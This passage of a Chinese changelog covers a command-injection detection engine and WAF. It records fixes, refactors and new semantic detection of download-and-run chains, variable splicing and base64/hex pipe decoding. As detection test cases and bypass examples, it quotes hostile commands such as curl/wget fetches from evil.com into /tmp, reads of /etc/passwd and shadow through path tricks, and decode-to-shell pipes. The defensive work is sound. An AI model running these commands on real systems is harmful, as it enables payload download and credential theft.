- 回归：`make test` / `make eval` / `make asan` / BlazeHTTP 全量重跑，全部指标保持不变（TPR 167/170、FPR 0/122、whiteFP 0/33,219、cmd 41/41、latency ~0.44–0.46 µs/eval）。

**E. 代码精简（合并重复路径与样板，行为不变）**
- **WAF 适配层 `waf/cmdi_http.c`（972 → 911 行）**：`parse_pairs` / `parse_cookies` 合并为 `parse_kv()`（分隔符/去空白/`+`→空格参数化）；`unicode_decode` 与 `parse_json` 两处 `\uXXXX`（含代理对）解码合并为 `hex4_at()` / `utf8_put()` / `u_escape_at()`；`eval_param` 两处 URL 多层解码循环合并为 `url_chain()`；base64 文本还原的“可打印比例判定 + 输出”两轮循环合并；multipart 分片头部结束探测复用 `cmdi_http_head_end()`；`mem_ieq` / `ci_starts` 复用 `cmdi_ci_eq()`。
- **词分类 `src/cmdi_classify.c`（348 → 320 行）与 `src/cmdi_util.h`（46 → 66 行）**：新增内联 `cmdi_ci_eq()` / `cmdi_ci_suffix()`；`is_code_exec_sink` 的点分式与裸函数名两段后缀循环、`is_script_opt()` 逐项比较、`url_has_exec_ext()` 内层扩展名比较（顺带去掉重复的 `k < el` 条件）统一改用公共实现；`waf/cmdi_http.c` 的大小写比较同步复用。
- **参考服务 `service/cmdi_wafd.c`（868 → 857 行）**：9 处 `send_simple(4xx,...) + atomic_fetch_add(&m_status_4xx,1)` 样板收敛为 `reject(fd, code, err, keepalive)`；`parse_content_length` 上收为适配层 `cmdi_http_content_length()`（`include/cmdi_http.h`），`cmdi_http_inspect` 与 `cmdi_wafd` 共用；删除只写不读的 `cl_bad`。
- **CLI `src/cmdi_cli.c`（539 行，行数持平）**：7 个模式重复的 `cmdi_ruleset_load_file + 失败打印 + return 1` 三行样板收敛为 `load_rules()`（`--selftest` 保留其 stdout `FAIL` 输出格式）。
- **评测脚本 `tools/eval.py`（310 → 303 行）**：`read_tsv()` / `run_tsv()` 合并 `load_corpus` / `run_fixed` / `run_adv` / `run_hard_benign` 四处的 TSV 读取与引擎调用解析样板。
- 本轮净减约 87 行（`waf/cmdi_http.c` -61、`cmdi_classify.c` -28、`cmdi_wafd.c` -11、`tools/eval.py` -7、`cmdi_util.h` +20），消除 7 组重复逻辑/样板；`make all` 零警告，`make test`（selftest 38+7 + 服务 15 项）、`make eval`（TPR 167/170、FPR 0/122、adv 35/35、hard 0/90）、`make asan`（30 万 + 10 万 fuzz）、BlazeHTTP 全量（whiteFP 0/33,219 @60、th=40 109、cmd 41/41）、共享库 9 符号均与精简前一致。

**F. 外部评审问题修复（V3.4.1，2026-12-26）**

外部评审（86/100）指出 2 个代码级缺陷、3 个抗绕过盲区与若干工程加固项，逐项核实并修复：

1. **解析器未初始化字段（UB）**：`cmdi_parser.c` 的 `P p` 漏初始化 `qs_n` / `esc_n`，首词触发 `note_qsplit()` / `note_escape()` 时对栈垃圾值自增，可能随机误置 `CMP_WF_QSPLIT2` / `CMP_WF_ESC2` 导致偶发误报；已补 `p.qs_n = 0; p.esc_n = 0;`（并逐字段核查 P 的全部状态字段均有初始化）。
2. **`decode_depth` 未跨递归传递**：`eval_stream()` 内 `memset(&st, 0, ...)` 重建 `EvalState`，使规则包头 `CMDI_PARAM_DECODE_DEPTH`（=2）形同虚设（仅靠 `CMDI_MAX_NEST_DEPTH` 兜底）；为 `eval_stream()` 增加 `int decode_depth` 参数并在全部 9 处调用点透传（`-enc` 解码子层 +1）。验证：3 层嵌套 `powershell -enc` 在第 3 次解码前停止并置 `CMDI_SYN_DECODE_DEPTH`（`syn=0x00c0`），2 层内正常解码。
3. **`/etc` 白名单路径穿越**：`benign_etc_path()` 原条件允许任意子路径，`cat /etc/hosts/../shadow` 被豁免为 `ARG_PLAIN` 从而绕过系统路径提档；改为仅精确豁免文件本身（允许单个尾斜杠），且路径含 `..` 一律不豁免。
4. **路径规范化与协议头大小写**：`classify_arg()` 折叠前导多余 `/`（`//etc/passwd` → `/etc/passwd`）；含 `..` 的路径若最后一个 `..` 后直接进入敏感目录（`/etc/`、`/proc/`、`/bin/`、`/usr/bin/` 等）则按 `ARG_PATH_SYS` 处理（`/tmp/../etc/passwd` 不再降级为临时路径）；`http(s)://`、`ftp://` 分类、`url_has_exec_ext()`、`eval_arg_word()` 敏感实参快筛及 WAF 层绝对 URI 剥离统一改为大小写不敏感（`curl HTTP://evil.com/shell.sh` 命中 URL + 可执行扩展名，93 分）。
5. **路径前缀通配命令名**：`/bin/c?t /etc/passwd`、`/usr/bin/wh*ami` 原被 `unknown_name_ok()` 拒绝（`?`/`*` 不允许），敏感实参证据完全不结算；现放行以 `/` 开头的 `?*[]` 通配命令名，并以 `EvalState.glob_cmd` 让未知命令实参按已混淆上下文结算（敏感实参 → `UNKNOWN_CMD_SENSITIVE_ARG` 100 分；无敏感实参如 `/usr/local/lib/*.so` 仍 0 分，不误报）。
6. **工程加固**：新增 `CMDI_MAX_BLOB_SIZE = 16 MiB`，`cmdi_ruleset_load_memory()` / `load_file()` 在 `malloc` 前检查，超限返回 `CMDI_ERR_SIZE`（防 `rs->size = (uint32_t)len` 截断与超大文件 OOM）；`cmdi_eval` 顶层在输入不含 shell 元字符（`scan_has_escapement`）时跳过引号逃逸重扫，降低正常文本开销；`kw_of()` 关键字表及 `/etc`、`/proc` 白名单、`is_script_opt()`、`url_has_exec_ext()` 扩展名表预存长度，消除热路径循环内 `strlen`。
7. **评审提及但保留现状**：`P.slots[4][CMDI_WBUF]` 仍为 4 槽——`unget[2]` + `pend` + 当前词的最坏引用需要 4 槽轮转（`& 3` 位掩码零开销）；单次解析栈帧约 2.8 KiB、4 层递归约 13 KiB，常规 8 MiB 线程栈与主流协程栈余量充足，缩为 3 槽的 1 KiB 收益小于覆盖风险。
8. **测试与回归**：`rules/selftest.tsv` 增至 **44 条 eval 正例 + 7 条 blob 完整性**（新增 6 条：`/etc/hosts/../shadow`、`//etc/passwd`、`/tmp/../etc/passwd`、`HTTP://` 协议头、`/bin/c?t /etc/passwd`、无敏感实参路径 glob 不误报）；`make all` 零警告；`make test`（selftest 44+7 + 服务 15 项）、`make eval`（TPR 167/170、FPR 0/122、adv 35/35、hard 0/90）、`make asan`（30 万 + 10 万 fuzz）、BlazeHTTP 全量（33,877 文件 0 error、th=60 whiteFP 0/33,219、th=40 109、blackTP 46/658、cmd 41/41、分类不变）全部通过；`cmdi_ruleset_load_memory(16 MiB + 1)` 返回 `CMDI_ERR_SIZE`，正常 blob 加载不变；共享库仍导出 9 个 `CMDI_API` 符号；延迟约 0.38–0.46 µs/eval。

### 9.7 V3.5 流式语义事实层（2026-12-27）
版本 **3.5.0（API 4，blob v3 不变）**；规则包不变（437 条 / 19,088 B / `checksum=0xb50f85a5` / `sha256=05a1cad7...`）。

采用“**流式语义事实（Streaming Semantic Fact）+ 栈上短变量表 + 管道字面量**”而非堆分配 AST：保持零 `malloc`、逐词流式与 ~0.4–0.5 µs/eval 性能护城河，并补上三类语义盲区：

1. **单命令多实参协同（`arg_facts` 位图 + `CAP_*` 能力位）**：每条命令在栈上聚合 `FACT_URL / FACT_URL_EXEC / FACT_PATH_SYS / FACT_PATH_TMP / FACT_SCRIPT_OPT / FACT_VAR / FACT_GLOB` 与命令能力（`CAP_NET_DL / CAP_FILE_WRITE / CAP_EXEC_SINK / CAP_DESTROY / CAP_DECODE`，由规则类别派生，blob 不改）。`max_tier` 只能取单档最高分，无法表达“同时具备”的转移链；新增 `semantic_chain_score()` 在 `flush_unit` 做组合判定：外联下载 + 落地临时目录 `SEMANTIC_DOWNLOAD_LAND`=110、URL 带可执行扩展名 `SEMANTIC_DOWNLOAD_EXEC_LAND`=125、写入系统路径 `SEMANTIC_DOWNLOAD_SYS_TARGET`=120。`wget http://evil.com/x -O /tmp/x` 58（LOW，漏报）→ **110（HIGH，拦截）**；`curl http://cdn.example/logo.png` 仍 58 不误报。
2. **跨命令/变量轻量常量传播（`VarSlot[8]` + 解析器 `raw` 原文通道）**：解析器 `on_word` 新增内部 `raw/rawlen`（公共 API 不变），保留 `$NAME/${NAME}` 原文（原实现只留词骨架）；引擎 `ev_assign` 将纯字面量赋值写入栈上 8 槽 FIFO 常量表（`NAME ≤15`、值 `≤47`，无元字符），后续 `ev_word` 在命令位/参数位用 `var_expand()` 还原：`a=c; b=at; $a$b /etc/passwd` → 还原 `cat /etc/passwd` 125 分（`CMDI_SYN_VAR_EXPAND`，新增 bit 10）；`x=/etc/passwd; cat $x` → 125 分（原 90）。单引号内不展开、非纯字面量/超长不存储。
3. **管道字面量传递（`echo/printf` → `base64 -d` → 解释器）**：`flush_unit` 汇总 `echo/printf` 字面量到管道缓冲（`CMDI_WBUF` 上限）；`base64 -d/--decode` 解码上游字面量后再传给下游；解释器（`sh/bash/dash/zsh/...`）在未显式带 `-c` 脚本参数时把管道字面量当脚本递归求值（`PIPE_LITERAL_SCRIPT`）。`echo "cat /etc/passwd" | sh` → 145 分；`echo hi | base64 -d` 保持 80 不增误报；递归受 `CMDI_MAX_NEST_DEPTH` 与 `CMDI_WBUF` 约束。
4. **验证（回归不掉点）**：`make test`（selftest **53+7**，新增 9 条语义用例：3 条下载落地/可执行/系统目标 + 2 条变量拼接/常量参 + 1 条管道脚本 + 3 条正常对照、服务 15 项）；`make eval`：自建 292 语料 TPR **168/170 = 98.8%**（+1，原 167/170）、FPR **0/122**、语法对抗 **35/35**、困难正常 **0/90**、延迟 ~0.40–0.48 µs/eval；`make asan`（ASan/UBSan + 30 万 fuzz + 10 万 HTTP fuzz，修复开发中 `vb` 局部缓冲栈生命周期问题）通过；BlazeHTTP 全量 33,877 文件 0 error：阈值 60 白样本误报 **0/33,219**、阈值 40 保持 109、黑样本命中 46/658、命令注入子集 **41/41 = 100%**，与 V3.4.1 一致；共享库仍导出 9 个符号。
5. **取舍（尚未做）**：未建显式 AST/控制流图（按 ROI 规避节点池截断与堆分配）；规则表仍保留 base/权重/邻接矩阵，未完全降为“仅能力标签”；真实业务流量与 CTStack 绕过集的阈值校准仍属后续。

### 9.8 V3.5.1 缺陷 1–3 修复（2027-01-01）
版本 **3.5.1（API 4，blob v3 不变）**；规则包不变（437 条 / 19,088 B / `checksum=0xb50f85a5` / `sha256=05a1cad7...`）。

1. **无分隔符裸短命令漏报**：`start_unit()` 的独立折扣（`base/4`）原无条件作用于首命令，裸 `id`=15、`whoami`=21 落在阈值下。现新增 `sole_token_input()`（整段输入为单个裸命令词，忽略首尾空白，排除空白/分隔符/引号/变量/通配/路径分隔等字符）与 `bare_cmd_exempt()`（`id`/`whoami`/`uname`/`printenv`）：整段输入就是单条裸侦察命令且 `base ≥ 60` 时不再折扣，裸 `id`=60、`whoami`=85 达到告警档。其余裸词（`js`/`sh`/`php`/`ps` 等语言名或配置缩写）与其他自然语言文本仍按 `base/4` 处理——BlazeHTTP 白样本中 908 条 `"sdk_lib":"js"` / `"plan":"ps"` 类 JSON 值证明不能对所有命令放开。
2. **`/tmp` 无尾斜杠路径协同**：`classify_arg()` 原要求 `/tmp/`、`/var/tmp/`、`/dev/shm/` 带子路径，精确目录 `/tmp` 等落为 `ARG_PLAIN`；现精确目录同样归为 `ARG_PATH_TMP`，`arg_tier_floor()` 对目录本身给 1 档（`ls /tmp` 仍 23 分不误报）、目录下路径给 2 档。`wget http://evil.com/x -P /tmp`、`curl http://evil.com/x -o /tmp` 触发 `SEMANTIC_DOWNLOAD_LAND`=110（原 58），`curl http://evil.com/shell.sh -o /tmp`=125。
3. **管道字面量解码链扩展**：原只识别 `echo/printf → base64 -d → 解释器`。现解码器识别扩至 `base64` 选项簇（`-di`/`-D`/`--decode`，排除文件入参）、`xxd -r`（连续十六进制与 xxd 转储行，新增 `hex_decode_text()` 与 `CMDI_SYN_HEX_DECODE` bit 11）、`openssl enc -d -base64` / `openssl base64 -d`（排除 `-in` 文件输入）、解释器内联 `-c` 脚本读 stdin 并 base64 解码（python `b64decode` / perl `decode_base64($_)` / node `"base64"`+`readFileSync(0` / ruby `decode64` / php `base64_decode`，判据 `inline_b64_hint()`）；生产端 `printf` 支持格式串渲染（`%s`/`%b`/宽度精度、`%%`、缺省参数与格式回绕，`printf '%s\n' <b64> | base64 -d | sh` 与 `printf %s ...` 均能还原）与 `echo` 选项簇（`-ne`/`-en`）；新增无启发式反转义 `unescape_simple()`（`%b` 与格式字面量用）。解码后的字面量继续传给下游解释器按脚本递归（`PIPE_LITERAL_SCRIPT`）。
4. **验证**：`make all` 零警告；`make test`（selftest **61+7**，新增 8 条：裸 `id`/裸 `whoami`/`js` 不豁免、`wget -P /tmp`、`ls /tmp` 对照、`xxd -r`/`openssl`/`printf '%s'`/内联 python 解码管道，服务 15 项）通过；`make eval`：自建 292 语料 TPR **170/170 = 100%**（原 168/170，`standalone` 11/11）、FPR **0/122**、语法对抗 35/35、困难正常 0/90、延迟 ~0.45 µs/eval；`make asan`（ASan/UBSan + 30 万 fuzz + 10 万 HTTP fuzz）通过；BlazeHTTP 全量 33,877 文件 0 error：阈值 60 白样本误报 **0/33,219**、阈值 50 99、阈值 40 **109**（均与 V3.5 一致）、黑样本命中 46→**47/658**、命令注入子集 **41/41 = 100%**；共享库仍导出 9 个符号。

### 9.9 V3.5.2 圈复杂度治理与复用收敛（2027-01-01）
版本 **3.5.2（API 4，blob v3 不变）**；规则包与检测语义完全不变（437 条 / 19,088 B / `checksum=0xb50f85a5`）。

1. **治理口径**：以 `python3 -m lizard -l c --csv src waf service benchmark examples` 统计（CCN = 圈复杂度），要求全仓 C 函数 `CCN ≤ 16`。改造前 37 个函数超限（最高 `handle_conn` 56、`main` 55、`chunked_scan` 32、`loadgen main` 31、`read_response` 22、`eval_stream` 等）；改造后 **405 个函数 0 个超限**，均值 6.45，最高 16。
2. **分派表替代长条件链**：解析器 `lex_next`/`lex_plain` 收敛为 `LEX_TBL[256]` + `PLAIN_TBL` 查表（`lex_next` 约 6 CCN）；分类器路径/URL/选项判断拆为纯函数（`classify_unix_path`、`is_exec_option`、`url_has_exec_ext` 等）。
3. **公共助手复用/去重**：`cmdi_cli.c` 增加 `strip_eol`/`split_tsv3` 并由 selftest/TSV/bench 共用；`cmdi_decode.c` 的 `scan_hex2`/`scan_oct3` 同时服务 `unescape_simple` 与 `decode_backslash_escapes`；`printf` 宽度/精度共用 `pfmt_skip_digits`；引擎/适配层按阶段拆纯函数（`eval_cmd_word` / `eval_arg_word` / `flush_unit` / `conn_*` / `http_*`）。
4. **服务与基准拆分**：`cmdi_wafd.c` 的 `handle_conn` 拆为 `conn_read_head`/`conn_parse_head`/`conn_read_body`/`conn_dispatch`（及 `conn_control`/`conn_block`/`conn_forward`/`conn_pass_local`），`chunked_scan` 拆为 `crlf_find`/`chunk_hex_parse`/`chunk_trailer_done`，`main` 拆为参数表驱动解析（`opt_lookup`/`opt_apply`/`wafd_parse_args`）与 `wafd_serve`/`wafd_shutdown`；`loadgen.c` 的 `read_response` 与 `main` 拆为 `resp_head_end`/`resp_status`/`resp_content_length` 与 `lg_parse_args`/`lg_spawn`/`lg_join`/`lg_report`。
5. **回归中发现并修复**：`lex_delayed_var` 拆表后对未闭合 `!` 未推进 `pos` 导致含 `!` 的普通文本死循环；已改为回退普通字符 `!` 并推进，整份 292 语料批量执行恢复毫秒级。
6. **验证**：`make all` 零警告；`make test`（selftest 61+7、服务 15 项）通过；`make eval` TPR **170/170**、FPR 0/122、adv 35/35、hard 0/90、~450 ns/eval；`make asan`（ASan/UBSan + 30 万 fuzz + 10 万 HTTP fuzz）通过；BlazeHTTP 全量 33,877 文件 0 error：th60 whiteFP **0/33,219**、th50 99、th40 109、blackTP 47/658、cmd **41/41**；共享库仍导出 9 个符号。
